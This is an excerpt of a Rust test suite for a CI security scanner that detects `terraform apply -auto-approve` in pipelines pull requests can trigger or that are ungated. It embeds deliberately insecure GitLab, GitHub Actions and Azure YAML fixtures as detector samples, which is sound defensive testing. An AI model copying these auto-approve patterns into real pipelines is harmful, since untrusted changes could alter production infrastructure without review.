        assert_eq!(mq_findings.len(), 3, "{mq_findings:?}");
        for f in &mq_findings {
            assert_eq!(f.severity, Severity::Error);
            assert_eq!(f.symbol.as_deref(), Some("ci-terraform-auto-approve-pr"));
        }

        // 2 & 3 & 8. GitLab: parenthesized `&& !=` MR rule, `workflow.rules` MR allowance overridden
        // by branch-only job `rules:`/`only:`, and `default.before_script` / `default.after_script`.
        let gitlab_edges = r#"
workflow:
  rules:
    - if: '$CI_PIPELINE_SOURCE == "merge_request_event"'
    - if: '$CI_COMMIT_BRANCH == "main"'

default:
  before_script:
    - terraform apply -auto-approve

mr_parens:
  rules:
    - if: '($CI_PIPELINE_SOURCE == "merge_request_event" && $CI_MERGE_REQUEST_TARGET_BRANCH_NAME != "legacy")'
  script:
    - terraform apply -auto-approve

branch_only_gated:
  environment: production
  rules:
    - if: '$CI_COMMIT_BRANCH == "main"'
  script:
    - terraform apply -auto-approve

branch_only_ungated:
  only:
    - main
  script:
    - tofu apply --auto-approve
"#;
        let gl_findings = scan_ci_and_containers(".gitlab-ci.yml", gitlab_edges);
        let gl_summary: Vec<(usize, Severity, &str)> = gl_findings
            .iter()
            .map(|f| (f.line.unwrap_or(0), f.severity, f.symbol.as_deref().unwrap_or("")))
            .collect();
        assert_eq!(
            gl_summary,
            vec![
                (9, Severity::Error, "ci-terraform-auto-approve-pr"),
                (15, Severity::Error, "ci-terraform-auto-approve-pr"),
                (28, Severity::Warning, "ci-terraform-auto-approve-ungated"),
            ],
            "unexpected gitlab edge findings: {gl_findings:?}"
        );

        // 4, 6, 7. GHA: `!cancelled() && ...`, folded `if: >-`, empty `environment: # TODO`, and bare `-` step.
        let gha_edges = r#"
on: [push, pull_request]
jobs:
  negated_and_folded_if:
    runs-on: ubuntu-latest
    environment: production
    steps:
      - if: !cancelled() && github.event_name == 'push'
        run: terraform apply -auto-approve
      - if: >-
          !cancelled() &&
          github.ref == 'refs/heads/main' &&
          github.event_name == 'push'
        run: tofu apply --auto-approve
      -
        run: terraform apply -auto-approve
  empty_env_comment:
    runs-on: ubuntu-latest
    if: github.event_name == 'push'
    environment: # TODO
    steps:
      - run: terraform apply -auto-approve
"#;
        let gha_findings = scan_ci_and_containers(".github/workflows/gha-edges.yml", gha_edges);
        let gha_summary: Vec<(usize, Severity, &str)> = gha_findings
            .iter()
            .map(|f| (f.line.unwrap_or(0), f.severity, f.symbol.as_deref().unwrap_or("")))
            .collect();
        assert_eq!(
            gha_summary,
            vec![
                (16, Severity::Error, "ci-terraform-auto-approve-pr"),
                (22, Severity::Warning, "ci-terraform-auto-approve-ungated"),
            ],
            "unexpected gha edge findings: {gha_findings:?}"
        );

        // 5 & 9. Azure: `pr: branches: exclude:` without `include:` enables PRs; `pr: [ ]` disables PRs.
        let azure_exclude_pr = r#"
pr:
  branches:
    exclude:
      - main
steps:
  - script: terraform apply -auto-approve
"#;
        let az_excl = scan_ci_and_containers("azure-pipelines.yml", azure_exclude_pr);
        assert_eq!(az_excl.len(), 1, "{az_excl:?}");
        assert_eq!(az_excl[0].severity, Severity::Error);
        assert_eq!(az_excl[0].symbol.as_deref(), Some("ci-terraform-auto-approve-pr"));

        let azure_ws_empty_pr = r#"
trigger:
  - main
pr: [ ]
jobs:
  - deployment: DeployProd
    environment: production
    strategy:
      runOnce:
        deploy:
          steps:
            - script: terraform apply -auto-approve
"#;
        assert!(
            scan_ci_and_containers("azure-pipelines.yml", azure_ws_empty_pr).is_empty(),
            "Azure `pr: [ ]` with gated deployment must stay clean"
        );
    }
}
